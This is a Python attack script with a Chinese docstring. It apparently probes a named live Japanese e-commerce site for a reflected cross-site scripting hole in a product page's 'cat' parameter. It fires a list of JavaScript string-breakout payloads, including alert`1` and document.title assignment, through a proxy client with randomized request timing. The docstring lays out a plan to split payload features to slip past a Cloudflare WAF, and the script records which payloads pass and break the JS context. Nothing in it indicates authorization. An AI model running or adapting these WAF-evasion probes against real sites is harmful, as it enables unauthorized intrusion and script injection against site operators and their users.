"""找能真正逃出 JS 字符串、且不被 WAF 拦的完整载荷。

WAF 已知边界（上一轮）：
  单字符全部放行；__proto__ 与 %3Cscript%3E 被拦。
  403 是"组合"触发（' + ; + alert + // 同时出现）。

策略：拆散语义特征
  - 不用 alert(1)（数字括号组合），改用回调/事件
  - 用注释符的不同形态：//  /  /**/  / 换行
  - 用无括号的调用：alert`1`
"""
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
BASE = "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat="

CANDS = [
    ("A: base",            "ABC"),
    ("B: sq only",         "A'B"),
    ("C: sq+semi",         "A';B"),
    ("D: sq+comment",      "A'//"),
    ("E: close+noop",      "';1//"),
    ("F: close+str",       "';'x'//"),
    ("G: backtick call",   "';alert`1`//"),
    ("H: newline end",     "A'\nB"),
    ("I: block comment",   "A'/*"),
    ("J: paren-close",     "A')B"),
    ("K: close+comma",     "A',B"),
    ("L: jsvar",           "';var z=1//"),
    ("M: assign",          "A';document.title=1//"),
    ("N: src-less",        "A'+(1)+'"),
    ("O: concat break",    "A'+1+'"),
    ("P: unicode quote",   "A\u0027B"),
    ("Q: tab",             "A'\tB"),
    ("R: crlf",            "A'\r\nB"),
]

c = Client(rotate_every=0, min_gap=0.5, max_gap=1.0)
c.new_session()
c.get(B + "/", fetch_site="none")

for name, p in CANDS:
    url = B + BASE + quote(p, safe="")
    try:
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
    except Exception as e:
        print(f"  {name:18} EXC {e}")
        continue
    t = r.text
    waf = "cf-alert" in t or "cf-wrapper" in t
    # 关键：抓 JS 上下文里的原文
    import re
    m = re.search(r"'cat'\s*:\s*'([^']*)'", t)
    jsval = m.group(1) if m else None
    # 看 JS 字符串有没有被提前闭合（后面跟着非预期字符）
    broken = False
    if "'cat':" in t:
        seg = t[t.index("'cat':"):][:160]
        broken = seg.count("'") > 4

    print(f"  {name:18} {r.status:3} WAF={'BLOCK' if waf else 'pass':5} "
          f"jsval={jsval!r:22} broken={broken}")
